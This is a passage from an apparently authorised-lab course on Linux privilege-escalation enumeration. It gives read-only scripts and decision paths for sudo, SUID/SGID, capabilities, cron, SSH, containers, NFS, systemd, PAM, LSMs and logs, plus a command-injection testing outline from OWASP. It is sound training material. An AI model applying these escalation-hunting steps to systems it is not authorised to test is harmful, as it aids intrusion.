- Command-line arguments may reveal paths or configuration references, but can also expose secrets. Handle output carefully.

### systemd commands

```bash
systemctl list-units --type=service --state=running
systemctl list-unit-files --type=service
systemctl status SERVICE_NAME
systemctl cat SERVICE_NAME
```

Replace SERVICE\_NAME with an observed service. systemctl cat shows unit definitions and drop-ins where permissions allow.

### Cron and timers

```bash
cat /etc/crontab 2>/dev/null
ls -la /etc/cron.d /etc/cron.hourly /etc/cron.daily 2>/dev/null
crontab -l 2>/dev/null
systemctl list-timers --all 2>/dev/null
```

### What makes a task interesting?

1. Identify the schedule and execution account.
2. Trace the exact script/binary, working directory, environment and input files.
3. Check ownership, mode, ACLs and every parent directory.
4. Check PATH handling and command dependencies.
5. Confirm the task is enabled and actually runs.
6. Never alter a production task to test a theory.

**Module boundary:** Module 06 teaches service/scheduler discovery. This module assesses whether a discovered privileged task has an unsafe, user-influenced dependency.

### Bash helper — service and scheduler snapshot

```bash
#!/usr/bin/env bash
# Read-only service and scheduler inventory.
set -u

echo '=== RUNNING PROCESSES ==='
ps -eo user,pid,ppid,stat,args 2>/dev/null | head -n 60

echo '=== RUNNING SYSTEMD SERVICES ==='
if command -v systemctl >/dev/null 2>&1; then
  systemctl list-units --type=service --state=running --no-pager
else
  echo "systemctl unavailable; host may not use systemd."
fi

echo '=== SYSTEM CRON LOCATIONS ==='
for path in /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily; do
  if [[ -e "$path" ]]; then
    ls -ld "$path"
    [[ -f "$path" ]] && sed -n '1,160p' "$path"
    [[ -d "$path" ]] && ls -la "$path"
  fi
done

echo '=== SYSTEMD TIMERS ==='
if command -v systemctl >/dev/null 2>&1; then
  systemctl list-timers --all --no-pager 2>/dev/null || true
fi
```

**What it does:** Collects process owners, running service names, cron entries, and systemd timers.

**Expected output:** Process list and scheduler/service inventory. Some sections may be empty or inaccessible.

**Next step:** For each interesting privileged task, record execution identity, executable path, configuration path, permissions, and whether it is active. If systemd is absent, check init scripts, OpenRC, or supervisor.

</details>

<details>
<summary>Module 07 — Web server and application enumeration</summary>

### Objective

Understand the web application on Linux: its files, process identity, exposed services, configuration, logs, and input surfaces.

### Identify likely web services

```bash
ss -lntup
ps auxww | grep -Ei 'apache|httpd|nginx|php-fpm|tomcat|node|gunicorn|uwsgi' | grep -v grep
systemctl --type=service --state=running 2>/dev/null | grep -Ei 'apache|nginx|php|tomcat'
```

### Common locations (installation-dependent)

- Apache: /etc/apache2/, /etc/httpd/, /var/www/
- Nginx: /etc/nginx/, commonly /var/www/
- PHP-FPM: /etc/php/, /etc/php-fpm.d/
- Application deployments: /opt/, /srv/, /var/www/
- Logs: /var/log/apache2/, /var/log/nginx/, or application-specific paths

### Bash helper — web stack fingerprint

```bash
#!/usr/bin/env bash
# Identify likely web processes and common document roots.
set -u

echo '=== WEB-RELATED PROCESSES ==='
ps auxww 2>/dev/null | grep -Ei '[n]ginx|[a]pache2|[h]ttpd|[p]hp-fpm|[t]omcat|[g]unicorn|[u]wsgi|[n]ode'

echo '=== COMMON WEB ROOTS ==='
for path in /var/www /srv/www /usr/share/nginx/html; do
  if [[ -d "$path" ]]; then
    ls -ld "$path"
    find "$path" -maxdepth 2 -type f 2>/dev/null | head -n 40
  fi
done

echo '=== COMMON WEB CONFIG DIRECTORIES ==='
for path in /etc/nginx /etc/apache2 /etc/httpd; do
  [[ -d "$path" ]] && ls -ld "$path"
done
```

**What it does:** Identifies candidate web processes, common document roots, and configuration directories.

**Expected output:** Server processes and candidate paths. Missing paths may simply indicate a different installation layout.

**Next step:** Identify the service account, virtual hosts, framework, and logs. Map application entry points and parameters using an intercepting proxy and OWASP WSTG.

### OWASP connection — OS command injection

OWASP WSTG v4.2 section **WSTG-INPV-12: Testing for Command Injection** covers cases where application input reaches an operating-system command. Shell operators ;, &&, \|\|, \|, and command substitution have different execution semantics; they are not interchangeable.

**Authorised assessment workflow:**

1. Map request parameters, headers, and form fields.
2. Identify features that plausibly invoke OS utilities, such as diagnostics or file conversion.
3. Use a harmless controlled marker and compare normal versus modified responses.
4. Check response content, status, timing, and permitted out-of-band evidence.
5. Confirm server-side execution context and impact without accessing unrelated data.
6. Document root cause and remediation.

**Defensive lesson:** Prefer APIs that do not invoke a shell; pass arguments separately, validate against strict allowlists, run services with least privilege, and do not rely on a denylist of shell characters.

References: [OWASP WSTG v4.2 — Command Injection](https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/07-Input_Validation_Testing/12-Testing_for_Command_Injection/) · [OWASP WSTG — Methodology](https://wstg.owasp.org/v4.2/2-Introduction/)

</details>

<details>
<summary>Module 08 — Repeatable local enumeration</summary>

### Objective

Collect a baseline before testing individual privilege-escalation paths.

### Manual first pass

Run this baseline before following a specific lead:

```bash
whoami
id
hostname
uname -a
cat /etc/os-release
sudo -l
ip -brief address
ip route
ss -lntup
ps auxww
```

**How this fits:** This module creates a compact snapshot. Modules 09–24 explain each privilege path; Module 25 combines them into an evidence-led workflow.

### Bash helper — local enumeration report

```bash
#!/usr/bin/env bash
# Read-only Linux baseline for an authorised lab.
# Usage: bash linux_enum.sh
set -u
set -o pipefail

# Restrict report permissions before creating any output.
umask 077
HOST=$(hostname 2>/dev/null | tr -cd 'A-Za-z0-9._-' | cut -c1-60)
[[ -n "$HOST" ]] || HOST="unknown-host"
OUT=$(mktemp "./linux_enum_${HOST}_$(date +%Y%m%d_%H%M%S)_XXXXXX.txt") || {
  echo "[!] Could not create a private report file." >&2
  exit 1
}
trap 'echo "[+] Private report saved to: $OUT"' EXIT

{
  echo "Linux enumeration report"
  echo "Generated: $(date -Is 2>/dev/null || date)"
  echo "Host: $HOST"

  echo '===== IDENTITY ====='
  id
  whoami

  echo '===== OS / KERNEL ====='
  cat /etc/os-release 2>/dev/null || uname -a
  uname -r
  uname -m

  echo '===== SUDO RIGHTS ====='
  sudo -n -l 2>&1 || echo "Non-interactive sudo listing unavailable; run sudo -l manually if authorised."

  echo '===== NETWORK ====='
  ip -brief address 2>&1 || true
  ip route 2>&1 || true
  ss -lntup 2>&1 || true

  echo '===== PROCESSES ====='
  ps -eo user,pid,ppid,stat,args 2>&1 | head -n 100

  echo '===== SUID / SGID ====='
  find / -xdev -type f \( -perm -4000 -o -perm -2000 \) -print 2>/dev/null

  echo '===== CRON LOCATIONS ====='
  for p in /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily; do
    [[ -e "$p" ]] && ls -ld "$p"
  done

  echo '===== CAPABILITIES ====='
  if command -v getcap >/dev/null 2>&1; then
    getcap -r / 2>/dev/null
  else
    echo "getcap not installed"
  fi
} >"$OUT"

chmod 600 "$OUT" 2>/dev/null || true
echo "[+] Report created with restrictive permissions."
echo "[!] Review and redact sensitive host/process metadata before sharing."
```

**What it does:** Collects identity, OS, kernel, sudo visibility, network, process, SUID/SGID, cron-location, and capability information. It saves output to a timestamped text file in the current directory.

**Expected output:** A report filename and labelled sections. The process listing avoids a GNU-only sorting option. Process fields still vary by implementation. The SUID/SGID search uses -xdev so it does not cross onto other mounted filesystems. Permission errors are suppressed in broad searches, so empty output is not proof that no entries exist.

**Next step:** Review identity → sudo → groups → SUID/SGID → capabilities → cron → services/processes → credentials → kernel. Shortlist evidence-backed leads; do not treat every unusual entry as exploitable.

</details>

<details>
<summary>Module 09 — Sudo, SUID and SGID</summary>

### A. Sudo

```bash
sudo -l
sudo -n -l
sudo -V
```

- sudo -l lists commands the current user may run under sudo policy.
- sudo -n -l avoids an interactive password prompt.
- sudo -V reports installed sudo version and available configuration details.

**Decision path**

```txt
sudo -l shows a permitted command?
  → Record exact command, arguments, run-as identity, and tags such as NOPASSWD.
  → Review relevant Defaults such as SETENV, secure_path and env_keep where visible.
  → Check whether the program can read/write files, invoke other programs, or load configuration.
  → Compare the exact binary and privilege context with GTFOBins' Sudo section.
  → Reproduce only in an authorised lab; verify effective identity.
No useful rule, authentication required, or permission denied?
  → Treat these as different outcomes; continue to SUID/SGID and capabilities.
```

### B. SUID / SGID

```bash
find / -xdev -type f -perm -4000 -ls 2>/dev/null
find / -xdev -type f -perm -2000 -ls 2>/dev/null
```

- SUID (4000) makes an executable run with the file owner's effective UID, subject to system and filesystem behaviour.
- SGID (2000) makes an executable run with the file's group identity; on directories, SGID affects group inheritance.
- The permission bit alone does not prove a file is vulnerable.

### C. Inspect a candidate

```bash
stat /path/to/binary
file /path/to/binary
ls -l /path/to/binary
strings -a /path/to/binary | head -n 80
```

**Expected output:** Owner, group, mode, file type, and possibly readable strings.

**Next step:** Establish whether the file is standard for the distribution, check version and behaviour, then consult [GTFOBins](https://gtfobins.github.io/) for the exact binary and privilege context. Do not transfer a technique from Sudo to SUID or capabilities without checking prerequisites.

### Bash helper — portable SUID/SGID inventory

```bash
#!/usr/bin/env bash
set -u
for bit in 4000 2000; do
  [[ "$bit" == 4000 ]] && label="SUID" || label="SGID"
  echo "=== $label FILES (current filesystem only) ==="
  find / -xdev -type f -perm "-$bit" -print 2>/dev/null
done
```

**What it does:** Lists matching regular files without relying on GNU find's `-printf` extension.

**Expected output:** Candidate paths. Permission errors are suppressed for readability, so empty output is not conclusive. `-xdev` excludes other mounted filesystems.

**Next step:** Inspect candidates with `stat`, `namei`, package ownership tools and mount information. Prioritise unexpected custom paths and controllable dependencies, not every standard SUID binary.

</details>

<details>
<summary>Module 10 — Linux capabilities</summary>

### Objective

Identify programs granted specific privileges without traditional full-root SUID behaviour.

### Commands

```bash
getcap -r / 2>/dev/null
getcap /path/to/binary
getpcaps PID
```

- getcap displays file capabilities.
- getpcaps displays capabilities for a process ID where available.
- Linux divides traditional root privileges into smaller capability units. A capability is not automatically equivalent to unrestricted root.

### Examples to recognise

- cap\_setuid — permits changing process UID under defined conditions.
- cap\_net\_raw — permits raw and packet socket operations.
- cap\_net\_bind\_service — permits binding to privileged ports.
- cap\_dac\_read\_search — bypasses some file read and directory search permission checks.

### Decision path

```txt
Capability appears on a binary?
  → Record capability, file owner, mode, path, and binary version.
  → Determine what that capability permits.
  → Check whether normal program functionality exposes a misuse path.
  → Compare exact binary/context with GTFOBins and capabilities documentation.
No capabilities returned?
  → Check whether getcap is installed and whether the search could inspect the filesystem.
```

### Bash helper — capability inventory with status

```bash
#!/usr/bin/env bash
set -u
if ! command -v getcap >/dev/null 2>&1; then
  echo "[!] getcap unavailable (commonly supplied by libcap tools)."
  exit 2
fi
tmp=$(mktemp) || exit 1
err=$(mktemp) || { rm -f "$tmp"; exit 1; }
trap 'rm -f "$tmp" "$err"' EXIT
getcap -r / >"$tmp" 2>"$err"
status=$?
if [[ -s "$tmp" ]]; then
  echo "=== CAPABILITY RESULTS ==="
  cat "$tmp"
else
  echo "[!] No capability entries were returned."
fi
if [[ -s "$err" ]]; then
  echo "[!] Search produced errors; visibility may be incomplete."
  sed -n '1,20p' "$err"
fi
[[ $status -eq 0 ]] || echo "[!] getcap exited with status $status."
```

**What it does:** Separates returned capability entries from search errors and command status.

**Expected output:** File paths and capability sets, or a no-results message with possible warnings.

**Next step:** Inspect reported binaries and confirm capability semantics, binary behaviour, ownership, package version and execution context. Empty or partial output is not proof that no capabilities exist.

</details>

<details>
<summary>Module 11 — Cron, writable paths and service misconfigurations</summary>

### Objective

Find cases where a privileged task consumes a file, directory, command, or configuration that a lower-privileged user can influence.

### Inspect task definitions

```bash
cat /etc/crontab 2>/dev/null
ls -la /etc/cron.d /etc/cron.hourly /etc/cron.daily 2>/dev/null
crontab -l 2>/dev/null
systemctl list-timers --all 2>/dev/null
```

### Check permissions of a discovered path

```bash
namei -l /path/to/script
stat /path/to/script
test -w /path/to/script && echo "Writable" || echo "Not writable"
```

### What to validate

1. Which user executes the task?
2. What exact script or binary is executed?
3. Does it use absolute command paths?
4. Can the current user modify the script, parent directory, configuration, or input file?
5. Does the task actually run?
6. Are permissions meaningful under the mount and service execution context?

### Decision path

```txt
Privileged scheduled task found?
  → Identify execution user and schedule.
Script or dependency writable by current user?
  → Determine whether the task consumes it and whether the path can be replaced.
Not writable?
  → Check service configuration, sudo, capabilities, and credentials.
No cron entries?
  → Check systemd timers and service startup mechanisms.
```

**Safety:** Do not modify a root-owned script or service to prove impact on production. Use a disposable lab copy or controlled test environment.

</details>

<details>
<summary>Module 12 — Credential discovery and SSH review</summary>

### Objective

Identify exposed authentication material within authorised scope and understand SSH configuration.

### Common sources

- Application configuration files.
- Service environment files.
- Deployment scripts and backups.
- User shell configuration and history.
- SSH client/server configuration.
- Database connection settings.
- Files with overly broad read permissions.

### SSH commands

```bash
ls -la ~/.ssh 2>/dev/null
stat ~/.ssh 2>/dev/null
grep -Ei '^[[:space:]]*(Include|Match|PermitRootLogin|PasswordAuthentication|PubkeyAuthentication|AllowUsers|AllowGroups)' /etc/ssh/sshd_config 2>/dev/null
ss -lntp | grep ':22'
```

Where OpenSSH server tools are installed and access is authorised, use `sshd -T` to inspect parsed effective settings. Context-dependent Match rules may require connection parameters (user, host and address). A grep of the main configuration alone is not a complete effective-configuration check.

### Interpret SSH files

- Private keys should be accessible only to their intended owner.
- authorized\_keys controls public keys allowed to authenticate to that account.
- known\_hosts records server host keys known to the client; it is not a password store.
- sshd\_config settings may be overridden by included files or Match blocks.

### Bash helper — permission-focused SSH review

```bash
#!/usr/bin/env bash
# Check SSH file metadata without printing private-key contents.
set -u

for path in "$HOME/.ssh" "$HOME/.ssh/config" "$HOME/.ssh/authorized_keys" "$HOME/.ssh/known_hosts"; do
  if [[ -e "$path" ]]; then
    echo "=== $path ==="
    stat -c 'mode=%A owner=%U group=%G path=%n' "$path" 2>/dev/null || ls -ld "$path"
  fi
done

echo '=== SSH SERVER CONFIGURATION ==='
if [[ -r /etc/ssh/sshd_config ]]; then
  grep -Ei '^[[:space:]]*(PermitRootLogin|PasswordAuthentication|PubkeyAuthentication|AllowUsers|AllowGroups|Include|Match)' /etc/ssh/sshd_config
else
  echo "Server configuration not readable or not installed."
fi
```

**What it does:** Reports SSH file ownership/modes and selected server directives. It intentionally does not print private-key contents or passwords.

**Expected output:** SSH paths, permissions, and selected directives.

**Next step:** Investigate weak permissions, unexpected keys, unsafe authentication settings, and included configuration files. Validate credentials only against the account/service and scope they belong to.

</details>

<details>
<summary>Module 13 — Kernel and package assessment</summary>

### Objective

Determine whether a kernel or package weakness is plausible without jumping straight to exploit execution.

### Identify versions

```bash
uname -r
uname -m
cat /etc/os-release
dpkg -l 2>/dev/null | head
rpm -qa 2>/dev/null | head
```

### Decision path

```txt
Kernel version identified?
  → Identify distribution and package release too.
A public CVE appears to match?
  → Check affected/fixed versions, configuration prerequisites, and mitigations.
All prerequisites confirmed?
  → Prefer controlled reproduction in a disposable lab and document impact.
Version alone suggests a CVE?
  → Not enough evidence. Continue configuration-based enumeration first.
```

### Why kernel exploits are a late-stage option

- Kernel version strings may be distribution-patched even when they look old.
- Exploits can crash or destabilise a system.
- A matching version does not prove vulnerable configuration.
- Sudo, SUID, capabilities, cron, groups, or exposed credentials are often easier to validate safely.

References: [Linux kernel documentation](https://docs.kernel.org/) · [NVD](https://nvd.nist.gov/) · [Linux capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html)

</details>

<details>
<summary>Module 14 — Automated enumeration and tools</summary>

### LinPEAS

**Purpose:** Automates many Linux local-enumeration checks and highlights possible privilege-escalation leads.

**Use:** Run only in an authorised lab or assessment. Obtain it from the official [PEASS-ng repository](https://github.com/peass-ng/PEASS-ng).

**Interpretation:** Treat colour and severity hints as prioritisation, not proof. Confirm each lead manually: path, permissions, owner, version, and execution context. Do not blindly run suggested exploit commands.

### pspy

**Purpose:** Observes process execution without requiring root in many environments. It can reveal recurring tasks not obvious from readable cron configuration.

**Use:** Obtain it from the official [pspy repository](https://github.com/DominicBreuker/pspy). Run only where monitoring is authorised.

**Interpretation:** A recurring command is a lead. Identify its parent process, execution user, input files, and whether any dependency is writable.

### GTFOBins

**Purpose:** Reference for Unix binaries that may be misused in specific contexts such as Sudo, SUID, or capabilities.

**Workflow:** Identify binary → identify exact privilege context → read matching GTFOBins section → validate prerequisites → test in a lab → verify identity.

### Practical interpretation workflow

1. Run the tool only after confirming authorization, transfer rules and execution constraints.
2. Capture output in a protected location; avoid sending raw output to public services.
3. Select one high-value lead and reproduce it with a native command.
4. Confirm ownership, permissions, package version, mount options, execution identity and prerequisites.
5. Record false positives, inaccessible paths, missing tools and other visibility limits.
6. Stop testing once the objective is met; do not execute automated exploit suggestions blindly.

### Tool decision table

| Finding | Next check |
| --- | --- |
| Unknown process | ps, pstree, /proc/PID/ |
| Unknown listening port | ss, service status, process owner |
| SUID/SGID binary | stat, file, strings, GTFOBins |
| File capability | getcap, getpcaps, capabilities(7) |
| Scheduled task | cron files, systemd timers, pspy |
| Unknown web stack | process list, service manager, config paths |
| Possible kernel issue | distro package changelog, NVD, kernel docs |

</details>

<details>
<summary>Module 15 — Advanced permissions: ACLs, sticky bit, umask and path control</summary>

### Objective

Determine effective access by checking ACL entries, default permissions, directory semantics and every component of a filesystem path.

### ACLs

```bash
getfacl -p /path/to/file
getfacl -p /path/to/directory
```

- Named user/group ACL entries can grant access not obvious from basic mode bits.
- The ACL mask limits effective permissions for named users/groups and the owning group.
- A trailing `+` in `ls -l` commonly indicates an extended ACL; use `getfacl` to inspect the entries.
- Do not infer that no ACL exists when `getfacl` is missing or the path is inaccessible.

### Sticky bit

```bash
ls -ld /tmp /var/tmp
```

A shared writable directory often has mode `1777`. The sticky bit restricts deletion/rename of entries to the file owner, directory owner or privileged user. It does not make every file in the directory safe.

### umask

```bash
umask
umask -S
```

The umask removes permission bits from default file/directory creation modes. Check the service/task's own umask, not only the interactive shell's value.

### Parent path and symlink checks

```bash
namei -l /path/to/object
readlink -f /path/to/object
stat /path/to/object
```

A file may be protected while a parent directory is writable. Determine whether the process follows symlinks, whether the path can be replaced, and whether the task runs with privileges. Do not test by replacing files on a live system.

</details>

<details>
<summary>Module 16 — PATH, environment variables and dynamic linker concepts</summary>

### Objective

Understand how a process resolves commands and shared libraries, and identify unsafe dependencies in the exact execution context.

### PATH resolution

When a command is entered without an absolute path, the shell searches directories in PATH order. A privileged script that calls a program by bare name may be exposed if its execution environment contains an attacker-influenced directory.

```bash
printf '%s\n' "$PATH" | tr ':' '\n'
command -v service-command
type -a service-command
```

For a privileged scheduled task, inspect its configured PATH and execution context. Your interactive PATH is not authoritative evidence of the task's PATH.

### Environment variables

```bash
env | sort
```

Environment output can contain secrets. Do not paste raw output into notes or reports. Inspect only relevant variable names and redact values.

### Dynamic linker

Linux programs may load shared libraries through the dynamic linker. Understand:

- Runtime library search paths and RPATH/RUNPATH.
- `readelf -d` for dependency metadata.
- `LD_LIBRARY_PATH` and `LD_PRELOAD` as environment variables.
- Secure-execution restrictions: privileged execution commonly ignores or sanitises dangerous loader variables. Do not assume an LD\_PRELOAD technique works against SUID or sudo programs.
- Writable library directories or unsafe dependency paths are leads only when the exact program and execution context use them.

### Safe dependency inspection

```bash
file /path/to/program
readelf -d /path/to/program 2>/dev/null
objdump -p /path/to/program 2>/dev/null | grep NEEDED
```

Prefer static metadata tools such as readelf or objdump when inspecting an untrusted executable. Avoid ldd on untrusted binaries: depending on implementation and binary/interpreter behaviour, it may execute code. Use ldd only for trusted binaries and after checking the local manual.

**Next action:** Confirm the exact privileged execution path, environment sanitisation, binary dependencies and directory permissions. Validate in a disposable lab.

</details>

<details>
<summary>Module 17 — Docker, Podman, LXD/LXC and container boundaries</summary>

### Objective

Identify whether the current account can control a container runtime or whether the shell is already inside a container.

### Discovery

```bash
id
getent group docker
getent group lxd
getent group libvirt
ls -l /var/run/docker.sock /run/podman/podman.sock 2>/dev/null
command -v docker
command -v podman
command -v lxc
```

### Interpretation

- Membership of a runtime-management group may grant broad control over containers or the daemon. Verify actual socket/daemon permissions and policy.
- A Docker socket is a privileged control interface; inspect owner, group and mode.
- Podman may be rootless or rootful; do not assume the same security boundary as Docker.
- LXD/LXC access depends on daemon configuration and group/authorization policy.
- Root inside a container is not automatically root on the host. Inspect user namespaces, capabilities, mounts and runtime configuration.

### Container context checks

```bash
cat /proc/1/cgroup 2>/dev/null
readlink /proc/1/ns/pid 2>/dev/null
readlink /proc/1/ns/mnt 2>/dev/null
readlink /proc/1/ns/user 2>/dev/null
grep -E '^(Uid|Gid|Groups|Cap(Inh|Prm|Eff|Bnd|Amb)):' /proc/self/status
```

**Next action:** Determine whether the runtime interface is actually accessible, which identity controls it, and whether the scope includes host/container boundary testing. Do not start privileged containers or mount host paths on a production target to prove impact.

</details>

<details>
<summary>Module 18 — NFS, shared filesystems and mount security</summary>

### Objective

Assess shared filesystem configuration and understand how server-side export policy interacts with client-side identity and mount options.

### Client-side enumeration

```bash
findmnt -t nfs,nfs4,cifs
mount | grep -Ei 'nfs|cifs'
cat /etc/fstab 2>/dev/null
command -v showmount >/dev/null 2>&1 && showmount -e SERVER
```

Run remote share discovery only against authorised hosts. The absence of `showmount` or a response does not prove that no NFS service exists.

### Server-side concepts

Review export policy where you administer or are authorised to inspect the NFS server:

- `root_squash`: maps client root identity to an anonymous identity for the export.
- `no_root_squash`: disables that mapping and can create a serious trust-boundary risk if untrusted clients can write.
- `ro` vs `rw`: export access mode.
- Client host/network restrictions: determine who can mount the export.
- UID/GID mapping and filesystem permissions still matter.

### Client mount options

Check `nosuid`, `noexec`, `nodev`, `ro` and `rw`. These options can change how files on the mount behave.

### Decision path

```txt
NFS mount found?
  → Identify server/export, mount options and accessible paths.
Writable share?
  → Identify server-side export policy and effective UID/GID mapping.
no_root_squash suspected?
  → Verify server export configuration through authorised evidence; do not infer from client view alone.
```

**Next action:** Record export policy, client restrictions, mount options, ownership and access. Test any security impact in a controlled lab or with explicit authorisation.

</details>

<details>
<summary>Module 19 — Advanced systemd, scheduled tasks and service hardening</summary>

### Objective

Trace how services and scheduled tasks execute, then assess the privilege and sandboxing controls applied to each process.

### Inspect service definitions and effective properties

```bash
systemctl cat SERVICE_NAME
systemctl show SERVICE_NAME \
  -p FragmentPath -p DropInPaths -p User -p Group \
  -p ExecStart -p ExecStartPre -p EnvironmentFiles \
  -p WorkingDirectory -p NoNewPrivileges \
  -p CapabilityBoundingSet -p AmbientCapabilities \
  -p ProtectSystem -p ProtectHome -p PrivateTmp \
  -p PrivateDevices -p RestrictAddressFamilies \
  -p SystemCallFilter -p ReadWritePaths
```

- systemctl cat shows the unit file and drop-ins available to the manager.
- systemctl show displays manager-loaded properties; compare with source files and reload state where appropriate.
- Check service user/group, executable, arguments, working directory, environment files, restart behaviour and activation mechanism.

### Security properties to understand

| Property | Security effect |
| --- | --- |
| NoNewPrivileges= | Prevents privilege gain through execve, including setuid/setgid and file capabilities |
| CapabilityBoundingSet= | Restricts capabilities available to the service |
| AmbientCapabilities= | Grants selected capabilities across exec for supported non-root service setups |
| ProtectSystem= | Makes selected filesystem areas read-only to the service |
| ProtectHome= | Restricts access to home directories |
| PrivateTmp= | Gives the service a private /tmp and /var/tmp view |
| PrivateDevices= | Provides a restricted /dev view |
| RestrictAddressFamilies= | Limits socket address families |
| SystemCallFilter= | Applies seccomp-based system-call restrictions |
| ReadWritePaths= | Defines paths that remain writable inside the service filesystem namespace |

These settings are systemd-version and service-context dependent. An absent property does not automatically mean a service is vulnerable; evaluate its actual requirements and effective configuration.

### Scheduled task edge cases

- Cron has its own environment and PATH.
- Inspect anacron and at where installed.
- Consider systemd timer, socket and path activation, not only running services.
- Wildcard expansion, symlink handling and relative paths depend on the exact command and working directory.
- A writable file matters only if a privileged task consumes it in a security-relevant way.

### Process correlation

When monitoring is authorised, correlate process owner, parent PID, executable, arguments, schedule, working directory and dependencies. Process arguments can contain secrets; redact before reporting.

### Next action

Build an execution chain: scheduler/activation → service identity → unit/task → executable → dependencies → input files. Verify each permission boundary without modifying a live target.

</details>

<details>
<summary>Module 20 — /proc, process credentials, file descriptors, sockets and IPC</summary>

### Objective

Understand process metadata and local communication interfaces that may reveal service relationships or permission boundaries.

### Process metadata

```bash
PID=1234
ps -p "$PID" -o user,pid,ppid,stat,etime,args
readlink -f "/proc/$PID/exe" 2>/dev/null
readlink -f "/proc/$PID/cwd" 2>/dev/null
ls -l "/proc/$PID/fd" 2>/dev/null
grep -E '^(Name|Uid|Gid|Groups|CapInh|CapPrm|CapEff|CapBnd|CapAmb):' "/proc/$PID/status" 2>/dev/null
```

- `cmdline` and `environ` may contain secrets. Do not dump them wholesale into reports.
- `fd` entries can show open files and sockets, subject to permissions.
- Process UIDs/GIDs and capability fields help distinguish real/effective identity and granted privileges.
- Access to another process's `/proc` entries may be restricted by ptrace policy, namespaces or mount options.

### Unix sockets

```bash
ss -lxnp
find /run /var/run -type s -ls 2>/dev/null
```

Inspect socket owner/group/mode and identify the service that consumes it. A socket path may expose an administrative API only to accounts with the required permissions.

### IPC

```bash
command -v ipcs >/dev/null 2>&1 && ipcs -a
```

Shared memory, message queues and semaphores can reveal application architecture and access boundaries. Do not read or modify shared application memory without explicit scope.

**Next action:** Correlate process identity, executable, open descriptors, sockets and service configuration. Treat inaccessible metadata as a visibility limitation, not as evidence that the process is harmless.

</details>

<details>
<summary>Module 21 — Privilege authorization: polkit, PAM, su and doas</summary>

### Objective

Review privileged actions mediated outside ordinary sudo rules.

### Polkit discovery

```bash
command -v pkaction
pkaction --verbose 2>/dev/null
command -v pkcheck
ls -ld /etc/polkit-1 /etc/polkit-1/rules.d 2>/dev/null
```

- Polkit is an authorization framework used by services and applications to decide whether a subject may perform an action.
- pkaction lists registered actions; it does not prove that the current user is authorized to perform them.
- Review applicable rules and distribution-provided policy only where readable and in scope.
- Check subject identity, active/local session, groups, action ID and authentication requirement.
- pkexec runs a program as another user subject to polkit authorization; do not assume it grants unrestricted root.

### PAM (Pluggable Authentication Modules)

```bash
ls -l /etc/pam.d 2>/dev/null
grep -RInE '^[[:space:]]*(auth|account|password|session)' /etc/pam.d 2>/dev/null
```

PAM provides configurable authentication, account, password and session handling. Understand control flags such as required, requisite, sufficient and optional, plus included stacks. Do not change PAM files during an assessment; mistakes can lock out users or services.

### Alternative privilege-switching tools

```bash
command -v su
command -v doas
command -v pkexec
```

- su switches user identity subject to authentication and PAM policy.
- doas is a sudo alternative with its own configuration and policy syntax; paths vary by platform.
- Inspect installed version, policy file permissions, permitted users, target identity and command constraints.

### Decision path

Privileged helper/action found → identify action and policy → identify subject/session conditions → verify effective authorization safely → document exact scope. Tool presence alone does not prove authorization.

</details>

<details>
<summary>Module 22 — Linux security boundaries: LSM, AppArmor, SELinux and seccomp</summary>

### Objective

Understand controls that restrict process access beyond UID/GID and mode bits.

### Identify active security modules

```bash
cat /sys/kernel/security/lsm 2>/dev/null
command -v aa-status && aa-status
command -v getenforce && getenforce
sestatus 2>/dev/null
grep -E '^(Seccomp|Seccomp_filters|NoNewPrivs):' /proc/self/status
```

- LSM (Linux Security Module) is a kernel framework used by mechanisms such as AppArmor and SELinux.
- AppArmor commonly applies path-based profiles; check whether a profile is loaded and enforcing.
- SELinux uses labels and policy; distinguish enforcing, permissive and disabled states.
- seccomp filters restrict system calls available to a process.
- NoNewPrivs: 1 means the process cannot gain new privileges through execve, such as via setuid/setgid bits or file capabilities.

### AppArmor and SELinux interpretation

- A process may run as UID 0 yet remain constrained by mandatory access-control policy.
- A denied operation may be caused by LSM policy rather than Unix mode bits.
- Review relevant audit/journal denial records and the process profile or security context.
- Do not disable enforcement to make a test work.

### seccomp and process status

```bash
grep -E '^(Name|Uid|Gid|CapEff|CapBnd|NoNewPrivs|Seccomp|Seccomp_filters):' /proc/PID/status
```

Seccomp status 0 indicates disabled, 1 strict mode and 2 filter mode in the Linux proc status interface. Filter mode does not reveal the actual allowed syscall list by itself.

### Other confinement mechanisms

- Landlock can add unprivileged filesystem access restrictions on supported kernels.
- Yama can restrict ptrace relationships.
- Kernel lockdown and module-signature enforcement may constrain kernel modification.
- Availability and defaults vary by distribution, kernel build and boot configuration.

### Next action

Identify active mechanism → identify process and policy/context → correlate denials with logs → distinguish policy restriction from DAC permission failure. Record visibility limits and do not disable controls on a live target.

</details>

<details>
<summary>Module 23 — Host firewall, audit and authentication evidence</summary>

### Objective

Understand local traffic filtering and use logs/audit records to corroborate service and authentication behaviour.

### Firewall discovery

```bash
command -v nft && nft list ruleset
command -v iptables && iptables -S
command -v ufw && ufw status verbose
```

- nftables is the modern Linux packet-filtering framework; iptables may be a compatibility frontend or legacy backend.
- UFW is a management frontend and may not be installed.
- Listing rules may require elevated privileges; permission denied is a visibility limitation.
- Interpret chain, hook, priority, interface, address family, state and rule order.
- A listening socket alone does not prove remote reachability.

### Audit and log discovery

```bash
command -v auditctl && auditctl -s
command -v ausearch && ausearch -m USER_AUTH,USER_LOGIN -ts recent
journalctl --since today --no-pager 2>/dev/null | tail -n 80
```

- auditd may not be installed or enabled; absence of audit records does not prove absence of activity.
- journalctl availability depends on systemd and journal persistence.
- Authentication log paths vary by distribution.
- Access to logs is commonly restricted; do not bypass those controls.

### Interpretation discipline

- Correlate timestamps, service, PID, UID, source address and event type.
- Distinguish successful authentication, failed authentication, account-policy denial and service failure.
- Logs can be incomplete, rotated, remote, filtered or time-skewed.
- Command-line arguments and environment data may contain secrets.

### Next action

Use logs to corroborate a specific hypothesis, not as a substitute for direct configuration evidence. Preserve relevant records securely and redact personal data and secrets.

</details>

<details>
<summary>Module 24 — Package integrity, vendor patching and boot protections</summary>

### Objective

Assess software provenance and security updates without relying on upstream version strings alone.

### Identify package ownership and revision

```bash
# Debian / Ubuntu
dpkg-query -S /path/to/binary 2>/dev/null
dpkg-query -W -f='${Package} ${Version}\n' PACKAGE 2>/dev/null
dpkg -V PACKAGE 2>/dev/null

# RPM-based systems
rpm -qf /path/to/binary 2>/dev/null
rpm -q PACKAGE 2>/dev/null
